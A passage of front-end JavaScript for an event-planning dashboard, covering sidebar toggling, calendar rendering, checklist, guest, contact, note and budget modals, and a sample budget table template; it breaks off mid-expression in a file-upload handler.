      this.currentNoteId = null;
    }
  }

  toggleNoteArchive(noteId) {
    const note = this.notes.find((n) => n.id === noteId);
    if (note) {
      note.status = note.status === "archived" ? "active" : "archived";
      this.showNotesDetailView();
      this.showMessage(
        `Note ${
          note.status === "archived" ? "archived" : "unarchived"
        } successfully!`,
        "success"
      );
    }
  }
  // ...existing code...
  toggleSidebar() {
    const sidebar = document.getElementById("sidebar");
    const mainContent = document.getElementById("mainContent");

    this.sidebarCollapsed = !this.sidebarCollapsed;

    if (this.sidebarCollapsed) {
      sidebar.classList.add("collapsed");
      mainContent.classList.add("collapsed");
    } else {
      sidebar.classList.remove("collapsed");
      mainContent.classList.remove("collapsed");
    }

    // Store sidebar state
    localStorage.setItem("sidebarCollapsed", this.sidebarCollapsed);

    // Trigger resize event to update any dynamic content
    setTimeout(() => {
      window.dispatchEvent(new Event("resize"));
    }, 300);
  }

  toggleMobileSidebar() {
    const sidebar = document.getElementById("sidebar");
    const overlay = this.getOrCreateOverlay();

    if (sidebar.classList.contains("show")) {
      sidebar.classList.remove("show");
      overlay.classList.remove("show");
      document.body.style.overflow = "";
    } else {
      sidebar.classList.add("show");
      overlay.classList.add("show");
      document.body.style.overflow = "hidden";
    }
  }

  getOrCreateOverlay() {
    let overlay = document.querySelector(".sidebar-overlay");
    if (!overlay) {
      overlay = document.createElement("div");
      overlay.className = "sidebar-overlay";
      overlay.addEventListener("click", () => this.toggleMobileSidebar());
      document.body.appendChild(overlay);
    }
    return overlay;
  }

  setActiveNavLink(activeLink) {
    // Remove active class from all nav links
    const navLinks = document.querySelectorAll(".sidebar .nav-link");
    navLinks.forEach((link) => link.classList.remove("active"));

    // Add active class to clicked link
    activeLink.classList.add("active");
  }

  initializeMobileHandlers() {
    // Close mobile sidebar when clicking outside
    document.addEventListener("click", (e) => {
      const sidebar = document.getElementById("sidebar");
      const sidebarToggle = document.getElementById("sidebarToggleMain");

      if (
        window.innerWidth <= 768 &&
        sidebar.classList.contains("show") &&
        !sidebar.contains(e.target) &&
        !sidebarToggle.contains(e.target)
      ) {
        this.toggleMobileSidebar();
      }
    });

    // Handle swipe gestures for mobile
    this.initializeSwipeGestures();
  }

  initializeSwipeGestures() {
    let startX = 0;
    let endX = 0;

    document.addEventListener("touchstart", (e) => {
      startX = e.touches[0].clientX;
    });

    document.addEventListener("touchend", (e) => {
      endX = e.changedTouches[0].clientX;
      const diff = startX - endX;

      if (Math.abs(diff) > 50) {
        // Minimum swipe distance
        if (diff > 0 && startX < 50) {
          // Swipe left from edge - close sidebar
          const sidebar = document.getElementById("sidebar");
          if (sidebar.classList.contains("show")) {
            this.toggleMobileSidebar();
          }
        } else if (diff < 0 && startX < 50) {
          // Swipe right from edge - open sidebar
          const sidebar = document.getElementById("sidebar");
          if (!sidebar.classList.contains("show")) {
            this.toggleMobileSidebar();
          }
        }
      }
    });
  }

  generateCalendar() {
    const calendar = document.getElementById("calendar");
    if (!calendar) return;

    const year = this.currentDate.getFullYear();
    const month = this.currentDate.getMonth();

    // Update calendar header
    const calendarHeader = document.querySelector(".calendar-header h5");
    if (calendarHeader) {
      const monthNames = [
        "January",
        "February",
        "March",
        "April",
        "May",
        "June",
        "July",
        "August",
        "September",
        "October",
        "November",
        "December",
      ];
      calendarHeader.textContent = `${monthNames[month]} ${year}`;
    }

    // Create calendar grid
    const calendarGrid = document.createElement("div");
    calendarGrid.className = "calendar-grid";

    // Add day headers
    const dayHeaders = ["Sun", "Mon", "Tue", "Wed", "Thu", "Fri", "Sat"];
    dayHeaders.forEach((day) => {
      const dayHeader = document.createElement("div");
      dayHeader.className = "calendar-header-day";
      dayHeader.textContent = day;
      calendarGrid.appendChild(dayHeader);
    });

    // Get first day of month and number of days
    const firstDay = new Date(year, month, 1).getDay();
    const daysInMonth = new Date(year, month + 1, 0).getDate();
    const daysInPrevMonth = new Date(year, month, 0).getDate();

    // Add previous month's trailing days
    for (let i = firstDay - 1; i >= 0; i--) {
      const dayElement = this.createDayElement(daysInPrevMonth - i, true);
      calendarGrid.appendChild(dayElement);
    }

    // Add current month's days
    for (let day = 1; day <= daysInMonth; day++) {
      const dayElement = this.createDayElement(day, false);

      // Add highlighting for specific dates (based on the image)
      if (month === 4 && year === 2025) {
        // May 2025
        if (day === 1) {
          dayElement.classList.add("highlighted-purple");
        } else if (day === 10) {
          dayElement.classList.add("highlighted-green");
        } else if (day === 15) {
          dayElement.classList.add("highlighted-blue");
        } else if (day === 18) {
          dayElement.classList.add("highlighted-pink");
        } else if (day === 21) {
          dayElement.classList.add("today");
        }
      }

      // Mark today
      const today = new Date();
      if (
        day === today.getDate() &&
        month === today.getMonth() &&
        year === today.getFullYear()
      ) {
        dayElement.classList.add("today");
      }

      calendarGrid.appendChild(dayElement);
    }

    // Add next month's leading days
    const totalCells = calendarGrid.children.length - 7; // Subtract header row
    const remainingCells = 42 - totalCells; // 6 rows * 7 days - current cells
    for (let day = 1; day <= remainingCells && remainingCells < 7; day++) {
      const dayElement = this.createDayElement(day, true);
      calendarGrid.appendChild(dayElement);
    }

    // Clear existing calendar and add new one
    calendar.innerHTML = "";
    calendar.appendChild(calendarGrid);
  }

  createDayElement(day, isOtherMonth) {
    const dayElement = document.createElement("div");
    dayElement.className = "calendar-day";
    dayElement.textContent = day;

    if (isOtherMonth) {
      dayElement.classList.add("other-month");
    }

    dayElement.addEventListener("click", () => {
      this.selectDate(day, isOtherMonth);
    });

    return dayElement;
  }

  selectDate(day, isOtherMonth) {
    // Remove previous selection
    const selectedDays = document.querySelectorAll(".calendar-day.selected");
    selectedDays.forEach((day) => day.classList.remove("selected"));

    // Add selection to clicked day
    event.target.classList.add("selected");

    // Here you could emit an event or call a callback
    console.log(`Selected date: ${day}`);
  }

  previousMonth() {
    this.currentDate.setMonth(this.currentDate.getMonth() - 1);
    this.generateCalendar();
  }

  nextMonth() {
    this.currentDate.setMonth(this.currentDate.getMonth() + 1);
    this.generateCalendar();
  }

  goToToday() {
    this.currentDate = new Date();
    this.generateCalendar();
  }

  handleTabSwitch(tabButton) {
    // This is handled by Bootstrap, but you can add custom logic here
    const tabName = tabButton.textContent.trim();
    console.log(`Switched to tab: ${tabName}`);

    // You could load different data based on the active tab
    switch (tabName.toLowerCase()) {
      case "overview":
        this.loadOverviewData();
        break;
      case "checklist":
        this.loadChecklistData();
        break;
      case "guest list":
        this.loadGuestListData();
        break;
    }
  }

  loadOverviewData() {
    // Load overview data
    console.log("Loading overview data...");
  }

  loadChecklistData() {
    // Load checklist data
    console.log("Loading checklist data...");
  }

  loadGuestListData() {
    // Load guest list data
    console.log("Loading guest list data...");
  }

  handleChecklistChange(checkbox) {
    const item = checkbox.closest(".checklist-item");
    const text = item.querySelector(".checklist-text");

    if (checkbox.checked) {
      text.style.textDecoration = "line-through";
      text.style.opacity = "0.7";
    } else {
      text.style.textDecoration = "none";
      text.style.opacity = "1";
    }

    // Here you could save the checklist state to localStorage or send to server
    this.saveChecklistState();
  }

  saveChecklistState() {
    const checkboxes = document.querySelectorAll(
      '.checklist-item input[type="checkbox"]'
    );
    const checklistState = Array.from(checkboxes).map((checkbox) => ({
      text: checkbox.nextElementSibling.textContent,
      checked: checkbox.checked,
    }));

    localStorage.setItem("eventChecklistState", JSON.stringify(checklistState));
  }

  loadChecklistState() {
    const savedState = localStorage.getItem("eventChecklistState");
    if (savedState) {
      const checklistState = JSON.parse(savedState);
      const checkboxes = document.querySelectorAll(
        '.checklist-item input[type="checkbox"]'
      );

      checkboxes.forEach((checkbox, index) => {
        if (checklistState[index]) {
          checkbox.checked = checklistState[index].checked;
          this.handleChecklistChange(checkbox);
        }
      });
    }
  }

  handleLogout() {
    // Show confirmation dialog
    if (confirm("Are you sure you want to logout?")) {
      // Clear any stored data
      localStorage.removeItem("eventChecklistState");
      localStorage.removeItem("userSession");

      // Redirect to login page or show logout message
      alert("You have been logged out successfully!");

      // In a real application, you would redirect to login page
      // window.location.href = '/login';
    }
  }

  handleAddAccess() {
    // Close the module access modal
    const moduleAccessModal = bootstrap.Modal.getInstance(
      document.getElementById("moduleAccessModal")
    );
    if (moduleAccessModal) {
      moduleAccessModal.hide();
    }

    // Show success modal after a short delay
    setTimeout(() => {
      this.cleanupModalArtifacts();
      const successModal = new bootstrap.Modal(
        document.getElementById("successModal")
      );
      successModal.show();

      // Add event listener to continue button to change the button state
      const continueBtn = document.querySelector(
        '#successModal button[data-bs-dismiss="modal"]'
      );
      if (continueBtn) {
        continueBtn.addEventListener(
          "click",
          () => {
            this.changeInvitationStatus();
            setTimeout(() => this.cleanupModalArtifacts(), 100);
          },
          { once: true }
        );
      }
    }, 300);
  }

  changeInvitationStatus() {
    const notInvitedBtn = document.getElementById("notInvitedBtn");
    if (notInvitedBtn) {
      notInvitedBtn.className = "btn btn-success-custom";
      notInvitedBtn.innerHTML = '<i class="fas fa-check me-2"></i>Invited';
      notInvitedBtn.removeAttribute("data-bs-toggle");
      notInvitedBtn.removeAttribute("data-bs-target");
    }
  }

  // Checklist Methods
  showTemplateSelectionModal() {
    const templateModal = new bootstrap.Modal(
      document.getElementById("templateSelectionModal")
    );
    templateModal.show();
  }

  selectTemplate(option) {
    // Remove active class from all options
    document.querySelectorAll(".template-option").forEach((opt) => {
      opt.classList.remove("active");
    });

    // Add active class to selected option
    option.classList.add("active");
  }

  handleTemplateSelection() {
    // Hide template selection modal
    const templateModal = bootstrap.Modal.getInstance(
      document.getElementById("templateSelectionModal")
    );
    if (templateModal) {
      templateModal.hide();
    }

    // Clean up modal artifacts and show checklist content
    setTimeout(() => {
      this.cleanupModalArtifacts();
      document.getElementById("importTemplateView").classList.add("d-none");
      document
        .getElementById("checklistContentView")
        .classList.remove("d-none");
    }, 300);
  }

  showAddChecklistModal() {
    const addChecklistModal = new bootstrap.Modal(
      document.getElementById("addChecklistModal")
    );
    addChecklistModal.show();
  }

  handleAddChecklist() {
    const title = document.getElementById("checklistTitle").value;
    if (title.trim()) {
      // Here you would typically add the new checklist to the accordion
      console.log("Adding new checklist:", title);

      // Clear the form
      document.getElementById("checklistTitle").value = "";

      // Close modal
      const addChecklistModal = bootstrap.Modal.getInstance(
        document.getElementById("addChecklistModal")
      );
      if (addChecklistModal) {
        addChecklistModal.hide();
        setTimeout(() => this.cleanupModalArtifacts(), 100);
      }
    }
  }

  showAddTaskModal(category) {
    this.currentTaskCategory = category;
    const addTaskModal = new bootstrap.Modal(
      document.getElementById("addTaskModal")
    );
    addTaskModal.show();
  }

  handleAddTask() {
    const taskTitle = document.getElementById("taskTitle").value;
    const dueDate = document.getElementById("taskDueDate").value;
    const assignee = document.getElementById("taskAssignee").value;

    if (taskTitle.trim()) {
      // Here you would typically add the new task to the appropriate category
      console.log("Adding new task:", {
        title: taskTitle,
        dueDate: dueDate,
        assignee: assignee,
        category: this.currentTaskCategory,
      });

      // Clear the form
      document.getElementById("taskTitle").value = "";
      document.getElementById("taskDueDate").value = "";
      document.getElementById("taskAssignee").value = "";

      // Close modal
      const addTaskModal = bootstrap.Modal.getInstance(
        document.getElementById("addTaskModal")
      );
      if (addTaskModal) {
        addTaskModal.hide();
      }
    }
  }

  // Guest Management Methods
  showAddGuestModal() {
    const addGuestModal = new bootstrap.Modal(
      document.getElementById("addGuestModal")
    );
    addGuestModal.show();
  }

  handleAddGuest() {
    const firstName = document.getElementById("guestFirstName").value;
    const lastName = document.getElementById("guestLastName").value;
    const prefix = document.getElementById("guestPrefix").value;
    const relation = document.getElementById("guestRelation").value;
    const whatsapp = document.getElementById("guestWhatsapp").value;
    const invites = document.getElementById("guestInvites").value;

    if (firstName.trim() && lastName.trim()) {
      // Clear the form
      document.getElementById("guestFirstName").value = "";
      document.getElementById("guestLastName").value = "";
      document.getElementById("guestPrefix").value = "";
      document.getElementById("guestRelation").value = "";
      document.getElementById("guestWhatsapp").value = "";
      document.getElementById("guestInvites").value = "";

      // Close add guest modal
      const addGuestModal = bootstrap.Modal.getInstance(
        document.getElementById("addGuestModal")
      );
      if (addGuestModal) {
        addGuestModal.hide();
      }

      // Show success modal
      setTimeout(() => {
        document.getElementById(
          "guestSuccessName"
        ).textContent = `${firstName} ${lastName}`;
        document.getElementById("guestSuccessAction").textContent = "added";
        const successModal = new bootstrap.Modal(
          document.getElementById("guestSuccessModal")
        );
        successModal.show();
      }, 300);
    }
  }

  handleDeleteGuest() {
    const guestName = this.currentDeleteGuest;

    // Close delete confirmation modal
    const deleteModal = bootstrap.Modal.getInstance(
      document.getElementById("deleteGuestModal")
    );
    if (deleteModal) {
      deleteModal.hide();
    }

    // Show success modal for deletion
    setTimeout(() => {
      document.getElementById("guestSuccessName").textContent = guestName;
      document.getElementById("guestSuccessAction").textContent = "deleted";
      const successModal = new bootstrap.Modal(
        document.getElementById("guestSuccessModal")
      );
      successModal.show();
    }, 300);
  }

  // Design Studio Methods
  showDesignTemplateSelectionModal() {
    const designTemplateModal = new bootstrap.Modal(
      document.getElementById("designTemplateSelectionModal")
    );
    designTemplateModal.show();
  }

  showCreateStyleGuideModal() {
    const createStyleGuideModal = new bootstrap.Modal(
      document.getElementById("createStyleGuideModal")
    );
    createStyleGuideModal.show();
  }

  selectDesignTemplate(option) {
    // Remove active class from all design template options
    document.querySelectorAll(".design-template-option").forEach((opt) => {
      opt.classList.remove("active");
    });

    // Add active class to selected option
    option.classList.add("active");
  }

  handleDesignTemplateSelection() {
    // Hide template selection modal
    const templateModal = bootstrap.Modal.getInstance(
      document.getElementById("designTemplateSelectionModal")
    );
    if (templateModal) {
      templateModal.hide();
    }

    // Show design studio gallery view and hide initial view
    setTimeout(() => {
      document
        .getElementById("designStudioInitialView")
        .classList.add("d-none");
      document
        .getElementById("designStudioGalleryView")
        .classList.remove("d-none");
    }, 300);
  }

  handleCreateStyleGuide() {
    const title = document.getElementById("styleGuideTitle").value;
    if (title.trim()) {
      console.log("Creating new style guide:", title);

      // Clear the form
      document.getElementById("styleGuideTitle").value = "";

      // Close modal
      const createStyleGuideModal = bootstrap.Modal.getInstance(
        document.getElementById("createStyleGuideModal")
      );
      if (createStyleGuideModal) {
        createStyleGuideModal.hide();
      }

      // Show design studio gallery view instead of content view
      setTimeout(() => {
        document
          .getElementById("designStudioInitialView")
          .classList.add("d-none");
        document
          .getElementById("designStudioGalleryView")
          .classList.remove("d-none");
      }, 300);
    }
  }

  // New methods for Design Studio Gallery
  handleAddNote() {
    const noteText = document.getElementById("noteText");

    if (!noteText.value.trim()) {
      this.showMessage("Please enter note content", "error");
      return;
    }

    const newNote = {
      id: Date.now(),
      author: "John Doe",
      initials: "JD",
      date: new Date().toLocaleDateString("en-GB"),
      content: noteText.value.trim(),
      status: "active",
      avatarColor: "#22c55e",
    };

    this.notes.push(newNote);

    // Close modal
    const modal = bootstrap.Modal.getInstance(
      document.getElementById("addNoteModal")
    );
    modal.hide();

    // Show success modal
    setTimeout(() => {
      const successModal = new bootstrap.Modal(
        document.getElementById("noteSuccessModal")
      );
      successModal.show();
    }, 300);

    // Reset form
    noteText.value = "";

    // Refresh notes list
    this.showNotesDetailView();
  }

  // Budget Template Selection Methods
  selectBudgetTemplate(option) {
    // Remove active class from all budget template options
    document.querySelectorAll(".budget-template-option").forEach((opt) => {
      opt.classList.remove("active");
    });

    // Add active class to selected option
    option.classList.add("active");
  }

  handleBudgetTemplateSelection() {
    // Hide template selection modal
    const templateModal = bootstrap.Modal.getInstance(
      document.getElementById("budgetTemplateSelectionModal")
    );
    if (templateModal) {
      templateModal.hide();
    }

    // Show budget details modal after template selection
    setTimeout(() => {
      this.showBudgetDetailsModal();
    }, 300);
  }

  // Budget Methods
  showBudgetTemplateSelectionModal() {
    const budgetTemplateModal = new bootstrap.Modal(
      document.getElementById("budgetTemplateSelectionModal")
    );
    budgetTemplateModal.show();
  }

  showBudgetDetailsModal() {
    const budgetDetailsModal = new bootstrap.Modal(
      document.getElementById("budgetDetailsModal")
    );
    budgetDetailsModal.show();
  }

  handleBudgetDetailsSubmit() {
    const title = document.getElementById("budgetTitle").value;
    const amount = document.getElementById("budgetAmount").value;

    if (title.trim() && amount.trim()) {
      console.log("Adding budget section:", { title, amount });

      // Clear the form
      document.getElementById("budgetTitle").value = "";
      document.getElementById("budgetAmount").value = "";

      // Close modal
      const budgetDetailsModal = bootstrap.Modal.getInstance(
        document.getElementById("budgetDetailsModal")
      );
      if (budgetDetailsModal) {
        budgetDetailsModal.hide();
      }

      // Show success notification
      this.showNotification("Budget section added successfully!", "success");
    } else {
      this.showNotification("Please fill in all required fields", "error");
    }
  }

  handleResize() {
    // Handle responsive behavior on window resize
    const sidebar = document.getElementById("sidebar");
    const overlay = document.querySelector(".sidebar-overlay");

    if (window.innerWidth > 768) {
      // Desktop view
      sidebar.classList.remove("show");
      if (overlay) {
        overlay.classList.remove("show");
      }
      document.body.style.overflow = "";
    }
  }

  // Utility method to show notifications
  showNotification(message, type = "info") {
    // Create notification element
    const notification = document.createElement("div");
    notification.className = `alert alert-${type} alert-dismissible fade show position-fixed`;
    notification.style.cssText =
      "top: 20px; right: 20px; z-index: 9999; min-width: 300px;";
    notification.innerHTML = `
            ${message}
            <button type="button" class="btn-close" data-bs-dismiss="alert"></button>
        `;

    document.body.appendChild(notification);

    // Auto remove after 5 seconds
    setTimeout(() => {
      if (notification.parentNode) {
        notification.remove();
      }
    }, 5000);
  }

  // Method to animate elements on scroll
  initializeScrollAnimations() {
    const observerOptions = {
      threshold: 0.1,
      rootMargin: "0px 0px -50px 0px",
    };

    const observer = new IntersectionObserver((entries) => {
      entries.forEach((entry) => {
        if (entry.isIntersecting) {
          entry.target.style.animation = "fadeInUp 0.6s ease forwards";
        }
      });
    }, observerOptions);

    // Observe all section cards
    const sectionCards = document.querySelectorAll(".section-card");
    sectionCards.forEach((card) => {
      observer.observe(card);
    });
  }

  // Contact filtering methods
  filterContacts(searchTerm) {
    const rows = document.querySelectorAll(".contacts-table tbody tr");
    const lowerSearchTerm = searchTerm.toLowerCase();

    rows.forEach((row) => {
      const contactName =
        row.querySelector("td:nth-child(4) span")?.textContent.toLowerCase() ||
        "";
      const companyName =
        row.querySelector("td:nth-child(3)")?.textContent.toLowerCase() || "";
      const email =
        row.querySelector("td:nth-child(6)")?.textContent.toLowerCase() || "";
      const phone =
        row.querySelector("td:nth-child(5)")?.textContent.toLowerCase() || "";

      const matches =
        contactName.includes(lowerSearchTerm) ||
        companyName.includes(lowerSearchTerm) ||
        email.includes(lowerSearchTerm) ||
        phone.includes(lowerSearchTerm);

      row.style.display = matches ? "" : "none";
    });
  }

  filterContactsByCategory(category) {
    const rows = document.querySelectorAll(".contacts-table tbody tr");

    rows.forEach((row) => {
      const rowCategory =
        row.querySelector("td:nth-child(2)")?.textContent || "";
      const matches = !category || rowCategory === category;
      row.style.display = matches ? "" : "none";
    });
  }

  showAddContactModal() {
    // This would show an add contact modal
    console.log("Opening add contact modal...");
    this.showNotification("Add Contact feature coming soon!", "info");
  }

  // Modal cleanup method to fix fade artifacts
  cleanupModalArtifacts() {
    // Remove any lingering modal backdrops
    const backdrops = document.querySelectorAll(".modal-backdrop");
    backdrops.forEach((backdrop) => backdrop.remove());

    // Remove modal-open class from body
    document.body.classList.remove("modal-open");

    // Reset body padding that Bootstrap might have added
    document.body.style.paddingRight = "";

    // Restore body overflow
    document.body.style.overflow = "";
  }

  // Budget functionality methods
  addBudgetSection() {
    const container = document.getElementById("budgetSectionsContainer");
    if (!container) return;

    const sectionCount = container.children.length + 1;
    const sectionId = `section${sectionCount}`;

    const newSection = document.createElement("div");
    newSection.className = "budget-section mb-4";
    newSection.setAttribute("data-section-id", sectionId);

    newSection.innerHTML = `
            <div class="section-header d-flex justify-content-between align-items-center p-3" style="background-color: #F1EDE1; border-radius: 8px;">
                <div class="d-flex align-items-center">
                    <h6 class="mb-0">Venue - $ 11,000</h6>
                </div>
                <button class="btn btn-sm add-budget-item-btn" style="background-color: #9B4431; color: white; border-radius: 50%; width: 30px; height: 30px;" data-section="${sectionId}">
                    <i class="fas fa-plus"></i>
                </button>
            </div>
            
            <!-- Budget Table (Initially Hidden) -->
            <div class="budget-table-container d-none" id="budgetTable-${sectionId}">
                <div class="table-responsive">
                    <table class="table table-borderless budget-editable-table">
                        <thead>
                            <tr style="background-color: #F8F9FA;">
                                <th width="8%">Lock</th>
                                <th width="12%">Payment Proof</th>
                                <th width="15%">Category</th>
                                <th width="12%">Budget</th>
                                <th width="12%">Entered</th>
                                <th width="12%">Difference</th>
                                <th width="15%">Vendor Management</th>
                                <th width="12%">Payment Type</th>
                                <th width="12%">Payer</th>
                                <th width="10%">Status</th>
                                <th width="5%">Action</th>
                            </tr>
                        </thead>
                        <tbody id="budgetTableBody-${sectionId}">
                            <tr>
                                <td>
                                    <div class="form-check">
                                        <input class="form-check-input" type="checkbox" id="lock-${sectionId}-1" checked>
                                        <label class="form-check-label" for="lock-${sectionId}-1">
                                            <i class="fas fa-check text-success"></i>
                                        </label>
                                    </div>
                                </td>
                                <td>
                                    <div class="d-flex align-items-center">
                                        <i class="fas fa-paperclip text-primary me-2"></i>
                                        <span class="text-primary" style="cursor: pointer; text-decoration: underline;">Picture.png</span>
                                    </div>
                                </td>
                                <td>
                                    <input type="text" class="form-control form-control-sm border-0" value="Florist" style="background: transparent;">
                                </td>
                                <td>
                                    <input type="text" class="form-control form-control-sm border-0" value="$ 5000" style="background: transparent;">
                                </td>
                                <td>
                                    <input type="text" class="form-control form-control-sm border-0" value="$ 6000" style="background: transparent;">
                                </td>
                                <td>
                                    <span class="fw-bold text-danger">$ 1000</span>
                                </td>
                                <td>
                                    <div>
                                        <div class="text-dark fw-medium">Tyler Murphy</div>
                                        <div class="text-muted small">92456789</div>
                                    </div>
                                </td>
                                <td>
                                    <select class="form-select form-select-sm border-0" style="background: transparent;">
                                        <option value="cash" selected>Cash</option>
                                        <option value="bank">Bank Transfer</option>
                                        <option value="card">Card</option>
                                    </select>
                                </td>
                                <td>
                                    <select class="form-select form-select-sm border-0" style="background: transparent;">
                                        <option value="jonathan" selected>Jonathan Freeman</option>
                                        <option value="jose">Jose Mendoza</option>
                                        <option value="richard">Richard James</option>
                                        <option value="louis">Louis Smith</option>
                                        <option value="walter">Walter Reyes</option>
                                    </select>
                                </td>
                                <td>
                                    <select class="form-select form-select-sm border-0 text-danger" style="background: transparent;">
                                        <option value="unpaid" selected>Unpaid</option>
                                        <option value="paid">Paid</option>
                                        <option value="pending">Pending</option>
                                    </select>
                                </td>
                                <td>
                                    <button class="btn btn-outline-danger btn-sm" onclick="deleteBudgetRow(this)">
                                        <i class="fas fa-trash"></i>
                                    </button>
                                </td>
                            </tr>
                            <tr>
                                <td>
                                    <div class="form-check">
                                        <input class="form-check-input" type="checkbox" id="lock-${sectionId}-2">
                                    </div>
                                </td>
                                <td>
                                    <div class="d-flex align-items-center">
                                        <i class="fas fa-paperclip text-primary me-2"></i>
                                        <span class="text-primary" style="cursor: pointer; text-decoration: underline;">Picture.png</span>
                                    </div>
                                </td>
                                <td>
                                    <input type="text" class="form-control form-control-sm border-0" value="Photographer" style="background: transparent;">
                                </td>
                                <td>
                                    <input type="text" class="form-control form-control-sm border-0" value="$ 5000" style="background: transparent;">
                                </td>
                                <td>
                                    <input type="text" class="form-control form-control-sm border-0" value="$ 4000" style="background: transparent;">
                                </td>
                                <td>
                                    <span class="fw-bold text-success">$ 1000</span>
                                </td>
                                <td>
                                    <div>
                                        <div class="text-dark fw-medium">Jacob Evans</div>
                                        <div class="text-muted small">92456789</div>
                                    </div>
                                </td>
                                <td>
                                    <select class="form-select form-select-sm border-0" style="background: transparent;">
                                        <option value="">Select Type</option>
                                        <option value="cash" selected>Cash</option>
                                        <option value="bank">Bank Transfer</option>
                                        <option value="card">Card</option>
                                    </select>
                                </td>
                                <td>
                                    <select class="form-select form-select-sm border-0" style="background: transparent;">
                                        <option value="">Select Payer</option>
                                        <option value="jonathan">Jonathan Freeman</option>
                                        <option value="jose">Jose Mendoza</option>
                                        <option value="richard">Richard James</option>
                                        <option value="louis">Louis Smith</option>
                                        <option value="walter">Walter Reyes</option>
                                    </select>
                                </td>
                                <td>
                                    <select class="form-select form-select-sm border-0" style="background: transparent;">
                                        <option value="">Select Status</option>
                                        <option value="unpaid">Unpaid</option>
                                        <option value="paid">Paid</option>
                                        <option value="pending">Pending</option>
                                    </select>
                                </td>
                                <td>
                                    <button class="btn btn-outline-danger btn-sm" onclick="deleteBudgetRow(this)">
                                        <i class="fas fa-trash"></i>
                                    </button>
                                </td>
                            </tr>
                            <tr>
                                <td>
                                    <div class="form-check">
                                        <input class="form-check-input" type="checkbox" id="lock-${sectionId}-3">
                                    </div>
                                </td>
                                <td>
                                    <div class="d-flex align-items-center">
                                        <button class="btn btn-link text-primary p-0" style="text-decoration: underline;">
                                            Add Image
                                        </button>
                                    </div>
                                </td>
                                <td>
                                    <input type="text" class="form-control form-control-sm border-0" value="Videographer" style="background: transparent;">
                                </td>
                                <td>
                                    <input type="text" class="form-control form-control-sm border-0" value="$ 5000" style="background: transparent;">
                                </td>
                                <td>
                                    <input type="text" class="form-control form-control-sm border-0" value="$ 4000" style="background: transparent;">
                                </td>
                                <td>
                                    <span class="fw-bold text-success">$ 1000</span>
                                </td>
                                <td>
                                    <div>
                                        <div class="text-dark fw-medium">Tom Meyer</div>
                                        <div class="text-muted small">92456789</div>
                                    </div>
                                </td>
                                <td>
                                    <select class="form-select form-select-sm border-0" style="background: transparent;">
                                        <option value="bank" selected>Bank Transfer</option>
                                        <option value="cash">Cash</option>
                                        <option value="card">Card</option>
                                    </select>
                                </td>
                                <td>
                                    <select class="form-select form-select-sm border-0" style="background: transparent;">
                                        <option value="nick" selected>Nick Hugh</option>
                                        <option value="jonathan">Jonathan Freeman</option>
                                        <option value="jose">Jose Mendoza</option>
                                        <option value="richard">Richard James</option>
                                        <option value="louis">Louis Smith</option>
                                        <option value="walter">Walter Reyes</option>
                                    </select>
                                </td>
                                <td>
                                    <select class="form-select form-select-sm border-0 text-danger" style="background: transparent;">
                                        <option value="unpaid" selected>Unpaid</option>
                                        <option value="paid">Paid</option>
                                        <option value="pending">Pending</option>
                                    </select>
                                </td>
                                <td>
                                    <button class="btn btn-outline-danger btn-sm" onclick="deleteBudgetRow(this)">
                                        <i class="fas fa-trash"></i>
                                    </button>
                                </td>
                            </tr>
                            <tr>
                                <td>
                                    <div class="form-check">
                                        <input class="form-check-input" type="checkbox" id="lock-${sectionId}-4">
                                    </div>
                                </td>
                                <td>
                                    <div class="d-flex align-items-center">
                                        <i class="fas fa-paperclip text-primary me-2"></i>
                                        <span class="text-primary" style="cursor: pointer; text-decoration: underline;">Picture.png</span>
                                    </div>
                                </td>
                                <td>
                                    <input type="text" class="form-control form-control-sm border-0" value="Florist" style="background: transparent;">
                                </td>
                                <td>
                                    <input type="text" class="form-control form-control-sm border-0" value="$ 1000" style="background: transparent;">
                                </td>
                                <td>
                                    <input type="text" class="form-control form-control-sm border-0" value="$ 1000" style="background: transparent;">
                                </td>
                                <td>
                                    <span class="fw-bold">$ 0</span>
                                </td>
                                <td>
                                    <div>
                                        <div class="text-dark fw-medium">Joe Mark</div>
                                        <div class="text-muted small">92456789</div>
                                    </div>
                                </td>
                                <td>
                                    <select class="form-select form-select-sm border-0" style="background: transparent;">
                                        <option value="cash" selected>Cash</option>
                                        <option value="bank">Bank Transfer</option>
                                        <option value="card">Card</option>
                                    </select>
                                </td>
                                <td>
                                    <select class="form-select form-select-sm border-0" style="background: transparent;">
                                        <option value="brandon" selected>Brandon G</option>
                                        <option value="jonathan">Jonathan Freeman</option>
                                        <option value="jose">Jose Mendoza</option>
                                        <option value="richard">Richard James</option>
                                        <option value="louis">Louis Smith</option>
                                        <option value="walter">Walter Reyes</option>
                                    </select>
                                </td>
                                <td>
                                    <select class="form-select form-select-sm border-0 text-danger" style="background: transparent;">
                                        <option value="unpaid" selected>Unpaid</option>
                                        <option value="paid">Paid</option>
                                        <option value="pending">Pending</option>
                                    </select>
                                </td>
                                <td>
                                    <button class="btn btn-outline-danger btn-sm" onclick="deleteBudgetRow(this)">
                                        <i class="fas fa-trash"></i>
                                    </button>
                                </td>
                            </tr>
                            <tr class="budget-total-row" style="background-color: #f8f9fa; border-top: 2px solid #dee2e6;">
                                <td colspan="2" class="fw-bold">Total :</td>
                                <td></td>
                                <td class="fw-bold">$ 1000</td>
                                <td class="fw-bold">$ 11,000</td>
                                <td class="fw-bold">$ 0</td>
                                <td colspan="5"></td>
                            </tr>
                        </tbody>
                    </table>
                </div>
            </div>
        `;

    container.appendChild(newSection);
    this.showNotification("New budget section added!", "success");
  }

  toggleBudgetTable(sectionId) {
    const table = document.getElementById(`budgetTable-${sectionId}`);
    if (!table) return;

    const btn = document.querySelector(`[data-section="${sectionId}"]`);
    const icon = btn.querySelector("i");

    if (table.classList.contains("d-none")) {
      // Show table
      table.classList.remove("d-none");
      icon.className = "fas fa-minus";
    } else {
      // Hide table
      table.classList.add("d-none");
      icon.className = "fas fa-plus";
    }
  }

  // Contact Management Methods
  showAddContactModal() {
    const modal = new bootstrap.Modal(
      document.getElementById("addContactModal")
    );
    modal.show();
  }

  showImportContactModal() {
    const modal = new bootstrap.Modal(
      document.getElementById("importContactModal")
    );
    modal.show();
  }

  handleFileSelection(event) {
    const files = event.target.files;
    const filesList = document.getElementById("filesList");
    const uploadedFilesList = document.getElementById("uploadedFilesList");

    if (files.length > 0) {
      filesList.innerHTML = "";
      Array.from(files).forEach((file) => {
        const fileItem = document.createElement("div");
        fileItem.className =
          "file-item d-flex justify-content-between align-items-center mb-2 p-2 border rounded";
        fileItem.innerHTML = `
                    <span><i class="fas fa-file"></i> ${file.name}</span>
                    <small class="text-muted">${(
                      file.size /
                      1024 /
                      1024
